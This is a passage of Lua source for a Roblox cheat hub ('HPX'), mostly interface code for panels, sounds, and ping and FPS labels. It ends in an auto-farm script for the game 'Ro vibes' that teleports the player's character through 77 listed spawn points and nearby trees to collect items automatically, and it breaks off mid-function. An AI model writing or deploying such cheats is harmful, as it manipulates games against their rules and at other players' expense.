	local userId = player.UserId

	local thumbnailType = Enum.ThumbnailType.HeadShot
	local thumbnailSize = Enum.ThumbnailSize.Size420x420

	local content, isReady = Players:GetUserThumbnailAsync(userId, thumbnailType, thumbnailSize)

	while not isReady do
		task.wait(0.5)
		content, isReady = Players:GetUserThumbnailAsync(userId, thumbnailType, thumbnailSize)
	end

	imageLabel.Image = content

end
local function WIQEUF_fake_script() -- Fake Script: StarterGui.HPX.mainFrame.AlternarPainel
    local script = Instance.new("LocalScript")
    script.Name = "AlternarPainel"
    script.Parent = Converted["_mainFrame"]
    local req = require
    local require = function(obj)
        local fake = fake_module_scripts[obj]
        if fake then
            return fake()
        end
        return req(obj)
    end

	local UserInputService = game:GetService("UserInputService")
	local SoundService = game:GetService("SoundService")

	local mainFrame = script.Parent

	local previousCleanup = mainFrame:FindFirstChild("HPXHCleanup")
	if previousCleanup and previousCleanup:IsA("BindableEvent") then
		previousCleanup:Fire()
		previousCleanup:Destroy()
	end
	local connections = {}
	local function connect(signal, callback)
		local connection = signal:Connect(callback)
		table.insert(connections, connection)
		return connection
	end
	local screenGui = mainFrame:FindFirstAncestorWhichIsA("ScreenGui")
	local mobileGui
	local releaseMobileInput

	-- =========================
	-- ?? SONS DOS BOTÕES
	-- =========================

	local hoverSound = Instance.new("Sound")
	hoverSound.Name = "HPXButtonHover"
	hoverSound.SoundId = "rbxassetid://6895079853"
	hoverSound.Volume =0.3
	hoverSound.Parent = SoundService

	local clickSound = Instance.new("Sound")
	clickSound.Name = "HPXButtonClick"
	clickSound.SoundId = "rbxassetid://124993589864467"
	clickSound.Volume = 0.3
	clickSound.Parent = SoundService


	local configuredButtons = setmetatable({}, { __mode = "k" })
	local function configurarBotao(obj)

		if obj:IsA("TextButton") or obj:IsA("ImageButton") then
			if configuredButtons[obj] then return end
			configuredButtons[obj] = true

			-- ??? Passou o mouse
			connect(obj.MouseEnter, function()
				hoverSound:Stop()
				hoverSound:Play()
			end)

			-- ??? Clicou
			connect(obj.Activated, function()
				clickSound:Stop()
				clickSound:Play()
			end)

		end
	end


	-- Configura os botões que já existem
	for _, obj in ipairs(mainFrame:GetDescendants()) do
		configurarBotao(obj)
	end

	-- Configura botões criados depois
	connect(mainFrame.DescendantAdded, function(obj)
		configurarBotao(obj)
	end)


	-- =========================
	-- ?? MINIMIZAR COM H
	-- =========================

	local function alternarPainel()
		if screenGui and not screenGui.Enabled then
			screenGui.Enabled = true
			mainFrame.Visible = true
		else
			mainFrame.Visible = not mainFrame.Visible
		end
	end

	connect(UserInputService.InputBegan, function(input, gameProcessed)

		if gameProcessed or UserInputService:GetFocusedTextBox() then
			return
		end

		if input.KeyCode == Enum.KeyCode.H then

			alternarPainel()
		end
	end)


	-- =========================
	-- ??? MOVER PAINEL
	-- =========================

	local movendo = false
	local inicioMouse
	local inicioFrame

	connect(mainFrame.InputBegan, function(input)

		if input.UserInputType == Enum.UserInputType.MouseButton1 then

			movendo = true

			inicioMouse = input.Position
			inicioFrame = mainFrame.Position
		end
	end)

	connect(mainFrame.InputEnded, function(input)

		if input.UserInputType == Enum.UserInputType.MouseButton1 then
			movendo = false
		end
	end)

	connect(UserInputService.InputChanged, function(input)

		if movendo and input.UserInputType == Enum.UserInputType.MouseMovement then

			local delta = input.Position - inicioMouse

			mainFrame.Position = UDim2.new(
				inicioFrame.X.Scale,
				inicioFrame.X.Offset + delta.X,

				inicioFrame.Y.Scale,
				inicioFrame.Y.Offset + delta.Y
			)
		end
	end)

	-- Atalho mobile fora do mainFrame: continua acessivel com o painel fechado.
	if screenGui and screenGui.Parent then
		mobileGui = Instance.new("ScreenGui")
		mobileGui.Name = "HPXMobileShortcut"
		mobileGui.ResetOnSpawn = false
		mobileGui.Enabled = false
		mobileGui.DisplayOrder = screenGui.DisplayOrder + 1
		mobileGui.ZIndexBehavior = Enum.ZIndexBehavior.Sibling
		mobileGui.ScreenInsets = Enum.ScreenInsets.CoreUISafeInsets
		mobileGui.SafeAreaCompatibility = Enum.SafeAreaCompatibility.None
		mobileGui.ClipToDeviceSafeArea = true
		mobileGui.Parent = screenGui.Parent

		local bounds = Instance.new("Frame")
		bounds.Name = "LimitesDaTela"
		bounds.BackgroundTransparency = 1
		bounds.BorderSizePixel = 0
		bounds.Position = UDim2.fromScale(0, 0)
		bounds.Size = UDim2.fromScale(1, 1)
		bounds.Active = false
		bounds.Parent = mobileGui

		local shortcut = Instance.new("TextButton")
		shortcut.Name = "AbrirFecharHPX"
		shortcut.AnchorPoint = Vector2.new(0, 0)
		shortcut.Position = UDim2.fromScale(0.025, 0.45)
		shortcut.Size = UDim2.fromScale(0.12, 0.12)
		shortcut.BorderSizePixel = 0
		shortcut.BackgroundColor3 = Color3.fromRGB(10, 15, 30)
		shortcut.Text = ""
		shortcut.AutoButtonColor = false
		shortcut.Active = true
		shortcut.Parent = bounds
		local corner = Instance.new("UICorner")
		corner.CornerRadius = UDim.new(0.5, 0)
		corner.Parent = shortcut
		-- Camadas suaves ao redor do circulo criam o brilho azul-escuro neon.
		for index, layer in ipairs({ { 8, 0.94 }, { 4, 0.78 } }) do
			local glow = Instance.new("UIStroke")
			glow.Name = "BrilhoAzul" .. index
			glow.Color = Color3.fromRGB(25, 65, 190)
			glow.Thickness = layer[1]
			glow.Transparency = layer[2]
			glow.ApplyStrokeMode = Enum.ApplyStrokeMode.Border
			glow.Parent = shortcut
		end
		local border = Instance.new("UIStroke")
		border.Name = "BordaNeon"
		border.Color = Color3.fromRGB(25, 65, 190)
		border.Thickness = 2
		border.ApplyStrokeMode = Enum.ApplyStrokeMode.Border
		border.Parent = shortcut
		local cat = Instance.new("ImageLabel")
		cat.Name = "GatoDrucord"
		cat.BackgroundTransparency = 1
		cat.AnchorPoint = Vector2.new(0.5, 0.5)
		cat.Position = UDim2.fromScale(0.5, 0.5)
		cat.Size = UDim2.fromScale(0.76, 0.76)
		cat.Image = "rbxassetid://103468753888091"
		cat.ScaleType = Enum.ScaleType.Fit
		cat.Active = false
		cat.Parent = shortcut

		local pointer
		local pointerConnection
		-- Keep the release state until Activated fires, regardless of event order.
		local gestures = setmetatable({}, { __mode = "k" })
		local buttonPixels = 44
		local function finishPointer(input, canceled)
			if not pointer or (input and input ~= pointer) then return end
			local gesture = gestures[pointer]
			if gesture then
				gesture.finished = true
				gesture.canceled = gesture.canceled or canceled or pointer.UserInputState == Enum.UserInputState.Cancel
			end
			pointer = nil
			if pointerConnection then pointerConnection:Disconnect(); pointerConnection = nil end
		end
		releaseMobileInput = function() finishPointer(nil, true) end
		local function pointerPosition(input)
			return Vector2.new(input.Position.X, input.Position.Y)
		end
		local function clampShortcut(x, y)
			local width, height = bounds.AbsoluteSize.X, bounds.AbsoluteSize.Y
			if width <= 0 or height <= 0 then return end
			local remainingX = math.max(0, width - buttonPixels)
			local remainingY = math.max(0, height - buttonPixels)
			local marginX = math.min(8, remainingX / 2)
			local marginY = math.min(8, remainingY / 2)
			x = math.clamp(x, marginX, remainingX - marginX)
			y = math.clamp(y, marginY, remainingY - marginY)
			shortcut.Position = UDim2.fromScale(x / width, y / height)
		end
		local desktopSize = mainFrame.Size
		local function fitPanel()
			local size = screenGui.AbsoluteSize
			if size.X <= 0 or size.Y <= 0 then return end
			if not mobileGui.Enabled then
				mainFrame.Size = desktopSize
				return
			end
			-- Área útil do aparelho após notch, barra superior e limites de segurança.
			local portrait = size.Y > size.X
			local aspect = mainFrame.UIAspectRatioConstraint.AspectRatio
			local width = math.min(size.X * (portrait and .80 or .61), size.Y * .70 * aspect, 650)
			mainFrame.Size = UDim2.fromScale(width / size.X, width / (aspect * size.Y))
		end
		local movedShortcut = false
		local function fitShortcut()
			local width, height = bounds.AbsoluteSize.X, bounds.AbsoluteSize.Y
			if width <= 0 or height <= 0 then return end
			-- Alvo de toque legivel, limitado ate em uma janela muito pequena.
			buttonPixels = math.min(math.clamp(math.min(width, height) * 0.12, 44, 60), width, height)
			shortcut.Size = UDim2.fromScale(buttonPixels / width, buttonPixels / height)
			if not movedShortcut then
				clampShortcut(.025 * width, (height > width and .16 or .45) * height)
			else
				clampShortcut(shortcut.Position.X.Scale * width, shortcut.Position.Y.Scale * height)
			end
		end
		local function updateMobileVisibility()
			-- Touch-first tambem permite testar no emulador mobile do Studio.
			mobileGui.Enabled = UserInputService.TouchEnabled
				and (not UserInputService.KeyboardEnabled or UserInputService.PreferredInput == Enum.PreferredInput.Touch)
			fitPanel()
			if not mobileGui.Enabled then finishPointer(nil, true) end
			fitShortcut()
		end
		local function updateShortcutState()
			local open = mainFrame.Visible and screenGui.Enabled
			shortcut:SetAttribute("PainelAberto", open)
		end
		local function beginPointer(input)
			if not mobileGui.Enabled then return end
			if input.UserInputType ~= Enum.UserInputType.Touch and input.UserInputType ~= Enum.UserInputType.MouseButton1 then return end
			if pointer and (pointer.UserInputState == Enum.UserInputState.End or pointer.UserInputState == Enum.UserInputState.Cancel) then finishPointer(pointer) end
			if pointer == input then return end
			if pointer then gestures[input] = { canceled = true }; return end
			pointer = input
			gestures[input] = {
				start = pointerPosition(input),
				buttonStart = Vector2.new(shortcut.Position.X.Scale * bounds.AbsoluteSize.X, shortcut.Position.Y.Scale * bounds.AbsoluteSize.Y),
				dragged = false, canceled = false, activated = false,
			}
			if input.Changed then
				pointerConnection = input.Changed:Connect(function(property)
					if property == "UserInputState" and (input.UserInputState == Enum.UserInputState.End or input.UserInputState == Enum.UserInputState.Cancel) then
						finishPointer(input)
					end
				end)
			end
		end
		connect(shortcut.InputBegan, beginPointer)
		connect(cat.InputBegan, beginPointer)
		connect(UserInputService.InputChanged, function(input)
			if not pointer then return end
			local mouseDrag = pointer.UserInputType == Enum.UserInputType.MouseButton1 and input.UserInputType == Enum.UserInputType.MouseMovement
			if input ~= pointer and not mouseDrag then return end
			local gesture = gestures[pointer]
			local delta = pointerPosition(input) - gesture.start
			if delta.Magnitude >= math.max(12, buttonPixels * 0.25) then gesture.dragged = true end
			if gesture.dragged then movedShortcut = true clampShortcut(gesture.buttonStart.X + delta.X, gesture.buttonStart.Y + delta.Y) end
		end)
		connect(UserInputService.InputEnded, function(input)
			if not pointer then return end
			if input ~= pointer and not (pointer.UserInputType == Enum.UserInputType.MouseButton1 and input.UserInputType == Enum.UserInputType.MouseButton1) then return end
			finishPointer(pointer, input.UserInputState == Enum.UserInputState.Cancel)
		end)
		connect(shortcut.Activated, function(input)
			if not mobileGui.Enabled then return end
			if input and input.UserInputState == Enum.UserInputState.Cancel then return end
			local gesture = input and gestures[input]
			if gesture and (gesture.dragged or gesture.canceled or gesture.activated) then return end
			if pointer and input and input ~= pointer then return end
			if gesture then gesture.activated = true end
			-- The panel action must not depend on a notification/click sound loading.
			alternarPainel()
			pcall(function() clickSound:Stop(); clickSound:Play() end)
		end)
		connect(UserInputService.WindowFocusReleased, function() finishPointer(nil, true) end)
		connect(screenGui:GetPropertyChangedSignal("AbsoluteSize"), fitPanel)
		connect(bounds:GetPropertyChangedSignal("AbsoluteSize"), function()
			fitShortcut()
			if pointer then
				local gesture = gestures[pointer]
				gesture.start = pointerPosition(pointer)
				gesture.buttonStart = Vector2.new(shortcut.Position.X.Scale * bounds.AbsoluteSize.X, shortcut.Position.Y.Scale * bounds.AbsoluteSize.Y)
			end
		end)
		connect(UserInputService:GetPropertyChangedSignal("TouchEnabled"), updateMobileVisibility)
		connect(UserInputService:GetPropertyChangedSignal("KeyboardEnabled"), updateMobileVisibility)
		connect(UserInputService:GetPropertyChangedSignal("PreferredInput"), updateMobileVisibility)
		connect(mainFrame:GetPropertyChangedSignal("Visible"), updateShortcutState)
		connect(screenGui:GetPropertyChangedSignal("Enabled"), updateShortcutState)
		updateMobileVisibility()
		updateShortcutState()
		task.defer(fitShortcut)
	end

	-- Soltar fora do painel nao deve deixar o arrasto do mouse preso.
	connect(UserInputService.InputEnded, function(input)
		if input.UserInputType == Enum.UserInputType.MouseButton1 then movendo = false end
	end)
	connect(UserInputService.WindowFocusReleased, function() movendo = false end)

	local cleaned = false
	local function cleanup()
		if cleaned then return end
		cleaned = true
		if releaseMobileInput then releaseMobileInput() end
		for _, connection in ipairs(connections) do connection:Disconnect() end
		table.clear(connections)
		if mobileGui then mobileGui:Destroy() end
		hoverSound:Destroy()
		clickSound:Destroy()
	end
	local cleanupEvent = Instance.new("BindableEvent")
	cleanupEvent.Name = "HPXHCleanup"
	cleanupEvent.Parent = mainFrame
	connect(cleanupEvent.Event, cleanup)
	connect(mainFrame.Destroying, cleanup)

end
local function VOFSNTV_fake_script() -- Fake Script: StarterGui.HPX.mainFrame.configUS.NomeJogador
    local script = Instance.new("LocalScript")
    script.Name = "NomeJogador"
    script.Parent = Converted["_configUS"]
    local req = require
    local require = function(obj)
        local fake = fake_module_scripts[obj]
        if fake then
            return fake()
        end
        return req(obj)
    end

	local player = game.Players.LocalPlayer

	local usernameLabel = script.Parent:WaitForChild("username")

	usernameLabel.Text = player.DisplayName .. " ( " .. player.Name .. " )"
end
local function VMGJEF_fake_script() -- Fake Script: StarterGui.HPX.mainFrame.configUS.pingLabel.MedirPing
    local script = Instance.new("LocalScript")
    script.Name = "MedirPing"
    script.Parent = Converted["_pingLabel"]
    local req = require
    local require = function(obj)
        local fake = fake_module_scripts[obj]
        if fake then
            return fake()
        end
        return req(obj)
    end

	local Stats = game:GetService("Stats")

	local pingLabel = script.Parent
	local configFrame = pingLabel:FindFirstAncestor("configUS")
	local function configVisible()
		local node = configFrame
		while node do
			if node:IsA("GuiObject") and not node.Visible then return false end
			if node:IsA("LayerCollector") and not node.Enabled then return false end
			node = node.Parent
		end
		return true
	end

	pingLabel.BackgroundTransparency = 1
	pingLabel.TextStrokeTransparency = 1
	pingLabel.Visible = true

	while pingLabel.Parent do
		if not configVisible() then
			task.wait(2)
			continue
		end
		local ping = 0

		local success, result = pcall(function()
			return Stats.Network.ServerStatsItem["Data Ping"]:GetValue()
		end)

		if success and result then
			ping = math.floor(result)
		end

		pingLabel.Text = "PING: " .. ping .. " ms"

		if ping <= 60 then
			pingLabel.TextColor3 = Color3.fromRGB(0, 255, 0)
		elseif ping <= 120 then
			pingLabel.TextColor3 = Color3.fromRGB(255, 255, 0)
		else
			pingLabel.TextColor3 = Color3.fromRGB(255, 0, 0)
		end

		task.wait(1)
	end
end
local function YODQBM_fake_script() -- Fake Script: StarterGui.HPX.mainFrame.configUS.fpsLabel.MedirFPS
    local script = Instance.new("LocalScript")
    script.Name = "MedirFPS"
    script.Parent = Converted["_fpsLabel"]
    local req = require
    local require = function(obj)
        local fake = fake_module_scripts[obj]
        if fake then
            return fake()
        end
        return req(obj)
    end

	local RunService = game:GetService("RunService")

	local fpsLabel = script.Parent
	local configFrame = fpsLabel:FindFirstAncestor("configUS")
	local function configVisible()
		local node = configFrame
		while node do
			if node:IsA("GuiObject") and not node.Visible then return false end
			if node:IsA("LayerCollector") and not node.Enabled then return false end
			node = node.Parent
		end
		return true
	end

	fpsLabel.BackgroundTransparency = 1
	fpsLabel.TextStrokeTransparency = 1

	local fps = 0
	local frames = 0
	local lastTime = tick()

	RunService.RenderStepped:Connect(function()
		if not configVisible() then return end
		frames += 1

		if tick() - lastTime >= 1 then
			fps = frames
			frames = 0
			lastTime = tick()

			fpsLabel.Text = "FPS: " .. fps

			-- ?? FPS bom
			if fps >= 50 then
				fpsLabel.TextColor3 = Color3.fromRGB(0, 255, 0)

				-- ?? FPS médio
			elseif fps >= 30 then
				fpsLabel.TextColor3 = Color3.fromRGB(255, 255, 0)

				-- ?? FPS ruim
			else
				fpsLabel.TextColor3 = Color3.fromRGB(255, 0, 0)
			end
		end
	end)
end
local function UJVYA_fake_script() -- Fake Script: StarterGui.HPX.mainFrame.configUS.platformLabel.DetectarPlataforma
    local script = Instance.new("LocalScript")
    script.Name = "DetectarPlataforma"
    script.Parent = Converted["_platformLabel"]
    local req = require
    local require = function(obj)
        local fake = fake_module_scripts[obj]
        if fake then
            return fake()
        end
        return req(obj)
    end

	local UserInputService = game:GetService("UserInputService")

	local platformLabel = script.Parent

	platformLabel.BackgroundTransparency = 1
	platformLabel.TextStrokeTransparency = 1

	local plataforma = "Unknown"

	-- ?? Mobile
	if UserInputService.TouchEnabled and not UserInputService.KeyboardEnabled then
		plataforma = "?? Mobile"

		-- ?? Console
	elseif UserInputService.GamepadEnabled then
		plataforma = "?? Console"

		-- ?? PC
	else
		plataforma = "?? PC"
	end

	platformLabel.Text = "PLATAFORMA: " .. plataforma
end
local function VMKWJ_fake_script() -- Fake Script: StarterGui.HPX.mainFrame.Jogos.RoVibes.CmdGrimorio.AcaoGrimorio
    local script = Instance.new("LocalScript")
    script.Name = "AcaoGrimorio"
    script.Parent = Converted["_CmdGrimorio"]
    local req = require
    local require = function(obj)
        local fake = fake_module_scripts[obj]
        if fake then
            return fake()
        end
        return req(obj)
    end

	-- Ro vibes | Auto Grimorios 1.5 | 77 spawns + exploracao de arvores
	local createCore=function(...)
		local config=... or {}
		local Players=game:GetService("Players")
		local player=Players.LocalPlayer
		local now=config.Now or os.clock
		local FOLDER="GrimoriosLocal"
		local TREE_FOLDER="Tree"
		local SCAN_RADIUS=120 -- alcance de deteccao dos grimorios carregados no cliente
		local SCAN_SECONDS=0.35 -- tempo em cada ponto; menor = teleport mais rapido
		local TREE_DISTANCE=8
		local knownSpawns={}
		-- Pontos reais obtidos do HPX Console (77, removidas linhas duplicadas).
		local INITIAL_SPAWNS={
			Vector3.new(273.03, 7.86, -301.52),
			Vector3.new(284.29, 15.26, 554.57),
			Vector3.new(-95.08, 13.07, 378.94),
			Vector3.new(-410.23, 26.92, 403.36),
			Vector3.new(-138.88, 23.92, 782.65),
			Vector3.new(235.63, 14.44, 513.43),
			Vector3.new(189.64, 11.57, 711.55),
			Vector3.new(651.57, 6.92, 317.25),
			Vector3.new(-150.47, 2.76, -226.75),
			Vector3.new(-451.54, 26.99, 407.16),
			Vector3.new(-515.62, 26.70, 387.49),
			Vector3.new(-24.93, 2.18, 822.87),
			Vector3.new(-58.32, 7.44, -230.17),
			Vector3.new(-708.06, 7.54, -251.54),
			Vector3.new(-718.82, 1.96, 97.09),
			Vector3.new(-210.22, 22.49, 775.70),
			Vector3.new(-708.06, 1.99, -50.73),
			Vector3.new(-733.17, 26.89, 403.17),
			Vector3.new(284.56, 6.23, -217.77),
			Vector3.new(-124.43, 23.04, 433.90),
			Vector3.new(-584.50, 26.59, 355.73),
			Vector3.new(50.46, 8.66, 565.17),
			Vector3.new(-186.11, 9.71, 943.23),
			Vector3.new(306.80, 8.23, -166.66),
			Vector3.new(620.68, 0.23, 322.80),
			Vector3.new(10.58, 8.75, -284.29),
			Vector3.new(298.21, 8.37, -276.95),
			Vector3.new(224.84, 2.86, 995.01),
			Vector3.new(-474.98, 29.55, 539.39),
			Vector3.new(-586.86, 0.53, -253.20),
			Vector3.new(-706.46, 1.97, -204.69),
			Vector3.new(-715.00, 1.75, -167.50),
			Vector3.new(-390.42, 12.37, 741.74),
			Vector3.new(-217.63, 23.65, 557.80),
			Vector3.new(-58.99, 21.25, 974.76),
			Vector3.new(268.78, 32.69, 61.08),
			Vector3.new(23.14, 11.55, 527.78),
			Vector3.new(-57.15, 13.21, 137.62),
			Vector3.new(-737.14, 27.01, 395.98),
			Vector3.new(-680.77, 26.47, 428.35),
			Vector3.new(190.01, 7.55, 562.56),
			Vector3.new(-205.00, 2.77, -272.96),
			Vector3.new(-207.76, 2.91, 872.18),
			Vector3.new(67.46, 3.44, 392.74),
			Vector3.new(427.27, 0.18, -139.27),
			Vector3.new(-619.27, 3.14, 112.62),
			Vector3.new(10.14, 10.72, -163.39), -- Grimoire_26
			Vector3.new(-144.26, 13.66, 314.05), -- Grimoire_19
			Vector3.new(-66.19, 13.02, 632.31), -- Grimoire_104
			Vector3.new(-275.73, 27.98, 489.08), -- Grimoire_109
			Vector3.new(329.83, 27.75, 428.21), -- Grimoire_67
			Vector3.new(341.52, 3.99, 763.54), -- Grimoire_10
			Vector3.new(-64.32, 17.20, 453.70), -- Grimoire_96
			Vector3.new(-5.99, 14.51, 562.77), -- Grimoire_103
			Vector3.new(-152.93, 2.94, 715.81), -- Grimoire_53
			Vector3.new(-435.75, 25.90, 359.44), -- Grimoire_112
			Vector3.new(618.14, 0.18, 500.75), -- Grimoire_130
			Vector3.new(-16.46, 13.77, 295.72), -- Grimoire_98
			Vector3.new(528.58, 16.76, -69.81), -- Grimoire_85
			Vector3.new(-263.16, 10.30, 959.12), -- Grimoire_124
			Vector3.new(-20.18, 8.09, -281.31), -- Grimoire_28
			Vector3.new(-340.72, 9.01, -439.60), -- Grimoire_35
			Vector3.new(336.98, 4.69, -211.54), -- Grimoire_76
			Vector3.new(-656.69, 9.68, -294.90), -- Grimoire_39
			Vector3.new(-598.65, 24.01, 287.19), -- Grimoire_44
			Vector3.new(-173.84, 0.18, 794.95), -- Grimoire_1
			Vector3.new(39.97, 19.19, -123.40), -- Grimoire_25
			Vector3.new(344.27, 24.86, 474.50), -- Grimoire_66
			Vector3.new(37.60, 27.40, -23.79), -- Grimoire_24
			Vector3.new(349.84, 18.49, 538.39), -- Grimoire_65
			Vector3.new(-569.54, 6.08, -366.49), -- Grimoire_38
			Vector3.new(-341.08, 3.24, 920.55), -- Grimoire_122
			Vector3.new(-36.46, 27.08, 21.02), -- Grimoire_23
			Vector3.new(-156.13, 24.70, 567.64), -- Grimoire_106
			Vector3.new(-58.37, 6.19, 673.19), -- Grimoire_61
			Vector3.new(310.81, 29.41, -29.11), -- Grimoire_73
			Vector3.new(-702.68, 17.93, 525.20), -- Grimoire_120
		}
		local KNOWN_VISITS_PER_EXPLORE = 4 -- 4 spawns conhecidos, depois uma arvore
		local spawnOrder,spawnIndex,visitsSinceExplore={},1,0
		local newSpawns=0

		local nextScanUntil=0
		local app={Alive=true,Enabled=false,Phase="off",Status="Desligado",Available=0,Attempts=0,Confirmed=0,Earned=0,Observed=0,Unconfirmed=0,Hops=0,Errors=0,Interval=.45,OnChanged=nil}
		local connections,folderConnections,records={},{},{}
		local folder,current,worker,nextHop,lastHop=nil,nil,nil,0,nil
		local generation=0
		local route,routeIndex,routeRefresh={},1,0
		local random=Random.new()
		local held=tonumber(player:GetAttribute("GrimoireHeld"))
		local total=tonumber(player:GetAttribute("GrimoireQuantity"))
		local function disconnect(list)for _,c in ipairs(list)do c:Disconnect()end;table.clear(list)end
		local function notify()if app.OnChanged and app.Alive then pcall(app.OnChanged)end end
		local function status(phase,message)
			if app.Phase==phase and app.Status==message then return end
			app.Phase=phase;app.Status=message;notify()
		end
		local function errorRecord(err)
			app.Errors+=1;app.LastError=tostring(err);status("retry","Tentativa não concluída • tentando novamente")
		end
		local function connect(signal,fn,bucket)
			local c=signal:Connect(function(...)
				if not app.Alive then return end
				local ok,err=xpcall(fn,debug.traceback,...);if not ok then errorRecord(err)end
			end)
			table.insert(bucket or connections,c);return c
		end
		local function character()
			local c=player.Character
			local h=c and c:FindFirstChildOfClass("Humanoid")
			local r=c and c:FindFirstChild("HumanoidRootPart")
			if c and h and r and h.Health>0 and not r.Anchored and not h.Sit and not h.SeatPart then return c,h,r end
		end
		local function valid(token)return app.Alive and app.Enabled and token==generation end
		local function belongs(o)return folder and folder.Parent and o.Parent==folder end
		local function releasePrompt()
			if current and current.prompt then pcall(function()current.prompt:InputHoldEnd()end);current.prompt=nil end
		end
		local function clearCurrent()releasePrompt();current=nil end
		local function refreshRecord(o,record)
			if not belongs(o)then return end
			local part=o:IsA("BasePart")and o or o:FindFirstChild("Livro",true)
			if not part or not part:IsA("BasePart")then part=o:IsA("Model")and o.PrimaryPart or nil end
			if not part then part=o:FindFirstChildWhichIsA("BasePart",true)end
			record.part=part
			record.prompt=o:FindFirstChildWhichIsA("ProximityPrompt",true)
			record.name=tostring(o:GetAttribute("GrimorioName")or o.Name)
		end
		local function attach(o)
			if records[o]then refreshRecord(o,records[o]);return end
			-- Only direct children of the observed spawn folder are eligible.
			if not belongs(o)or not(o:IsA("Model")or o:IsA("BasePart"))then return end
			local record={connections={},retryAt=0,failures=0};records[o]=record
			refreshRecord(o,record)
			if not o:IsA("BasePart")then
				connect(o.DescendantAdded,function()refreshRecord(o,record)end,record.connections)
				connect(o.DescendantRemoving,function(child)if child==record.part then record.part=nil end end,record.connections)
			end
		end
		local function detach(o)
			local record=records[o];if not record then return end
			disconnect(record.connections);records[o]=nil
			if current and current.object==o then current.removed=true;current.removedAt=now()end
		end
		local function bind(newFolder)
			if newFolder==folder then return end
			clearCurrent();disconnect(folderConnections)
			for o,record in pairs(records)do disconnect(record.connections);records[o]=nil end
			folder=newFolder
			if folder then
				connect(folder.ChildAdded,attach,folderConnections)
				connect(folder.ChildRemoved,detach,folderConnections)
				for _,o in ipairs(folder:GetChildren())do attach(o)end
			end
		end
		for _,pos in ipairs(INITIAL_SPAWNS) do
			knownSpawns[#knownSpawns+1]={pos=pos,name="Conhecido"}
		end
		local function shuffleSpawns()
			spawnOrder={}
			for i=1,#knownSpawns do spawnOrder[i]=i end
			for i=#spawnOrder,2,-1 do
				local j=random:NextInteger(1,i)
				spawnOrder[i],spawnOrder[j]=spawnOrder[j],spawnOrder[i]
			end
			spawnIndex=1
		end
		local function saveSpawn(pos, name)
			for _,saved in ipairs(knownSpawns) do
				if (saved.pos-pos).Magnitude<=3 then return end
			end
			knownSpawns[#knownSpawns+1]={pos=pos,name=name}
			newSpawns+=1
			-- Nova posicao participara da rota na proxima rodada.
			print(string.format("[HPX GRIM NOVO SPAWN] X: %.2f | Y: %.2f | Z: %.2f | Total: %d | %s", pos.X,pos.Y,pos.Z,#knownSpawns,tostring(name)))
			notify()
		end
		local function nearest(root)
			local target,record,best=nil,nil,math.huge;local count=0
			for o,r in pairs(records)do
				if belongs(o)and r.part and r.part.Parent then
					count+=1
					local distance=(r.part.Position-root.Position).Magnitude
					if distance<=SCAN_RADIUS then
						saveSpawn(r.part.Position,r.name)
						if distance<best and now()>=r.retryAt then target,record,best=o,r,distance end
					end
				end
			end
			if app.Available~=count then app.Available=count;notify()end
			return target,record
		end
		local function move(char,root,position)
			if player.Character~=char or not root.Parent then return false end
			-- Translate the character by the root delta, preserving rig pivot offsets.
			char:PivotTo(CFrame.new(position-root.Position)*char:GetPivot())
			root.AssemblyLinearVelocity=Vector3.zero;root.AssemblyAngularVelocity=Vector3.zero
			return true
		end
		local function height(h,r,c)
			local y=h.HipHeight+r.Size.Y*.5+.35
			if h.RigType==Enum.HumanoidRigType.R6 then local leg=c:FindFirstChild("Left Leg");if leg then y+=leg.Size.Y end end
			return math.max(3,y)
		end
		local function shuffle()
			for i=#route,2,-1 do local j=random:NextInteger(1,i);route[i],route[j]=route[j],route[i]end
			routeIndex=1
		end
		-- Rota somente pelas arvores de Workspace.Map.Tree (ordem aleatoria).
		local function buildRoute(token)
			local map=workspace:FindFirstChild("Map")
			local trees=map and map:FindFirstChild(TREE_FOLDER)
			if not trees then routeRefresh=now()+3;status("waiting","Aguardando Workspace.Map.Tree");return false end
			local fresh={}
			for i,tree in ipairs(trees:GetChildren()) do
				if not valid(token) then return false end
				if tree:IsA("Model") or tree:IsA("BasePart") then
					local pos
					if tree:IsA("BasePart") then
						pos=tree.Position-Vector3.new(0,tree.Size.Y/2,0)
					else
						local lowest=math.huge
						for _,part in ipairs(tree:GetDescendants()) do
							if part:IsA("BasePart") then
								local y=part.Position.Y-part.Size.Y/2
								if y<lowest then lowest=y;pos=Vector3.new(part.Position.X,y,part.Position.Z) end
							end
						end
					end
					if pos then fresh[#fresh+1]=pos end
				end
				if i%50==0 then task.wait() end
			end
			if not valid(token) then return false end
			route=fresh;shuffle();routeRefresh=now()+30
			notify()
			return #route>0
		end
		local function exploreTrees(char,hum,root,token)
			if now()<nextHop then return end
			if now()>=routeRefresh or #route==0 then
				if not buildRoute(token) then nextHop=now()+2;return end
			end
			local params=RaycastParams.new()
			params.FilterType=Enum.RaycastFilterType.Exclude
			params.FilterDescendantsInstances={char,workspace:FindFirstChild(FOLDER)}
			params.IgnoreWater=false
			for _=1,math.min(#route,12) do
				if routeIndex>#route then shuffle() end
				local base=route[routeIndex];routeIndex+=1
				local offsets={Vector3.new(TREE_DISTANCE,0,0),Vector3.new(-TREE_DISTANCE,0,0),Vector3.new(0,0,TREE_DISTANCE),Vector3.new(0,0,-TREE_DISTANCE)}
				for _,offset in ipairs(offsets) do
					local origin=base+offset+Vector3.new(0,40,0)
					local hit=workspace:Raycast(origin,Vector3.new(0,-100,0),params)
					if hit and hit.Normal.Y>.65 and hit.Material~=Enum.Material.Water then
						local destination=hit.Position+Vector3.new(0,height(hum,root,char),0)
						if valid(token) and move(char,root,destination) then
							app.Hops+=1
							nextScanUntil=now()+SCAN_SECONDS
							nextHop=now()+math.max(SCAN_SECONDS,app.Interval)
							status("explore",string.format("Arvore %d/%d • analisando rapidamente",routeIndex-1,#route))
							notify()
							return
						end
					end
				end
			end
			nextHop=now()+1
			status("waiting","Procurando chao ao lado das arvores")
		end
		-- Explorar areas igual ao Candy: visitar spawns e pontos laterais aleatorios.
		-- Nunca depende da pasta Tree para continuar a rota.
		local RAIO_EXTRA=120
		local visitasLaterais=0
		local pontoBase=nil
		local function explore(char,hum,root,token)
			if now()<nextHop then return end
			local pos
			if pontoBase and visitasLaterais<1 then
				visitasLaterais+=1
				local ang=random:NextNumber(0,math.pi*2)
				pos=pontoBase+Vector3.new(math.cos(ang)*RAIO_EXTRA,0,math.sin(ang)*RAIO_EXTRA)
			else
				if spawnIndex>#spawnOrder or #spawnOrder==0 then shuffleSpawns() end
				local idx=spawnOrder[spawnIndex]
				if not idx then nextHop=now()+1;return end
				spawnIndex+=1
				local info=knownSpawns[idx]
				if not info then return end
				pontoBase=info.pos
				visitasLaterais=0
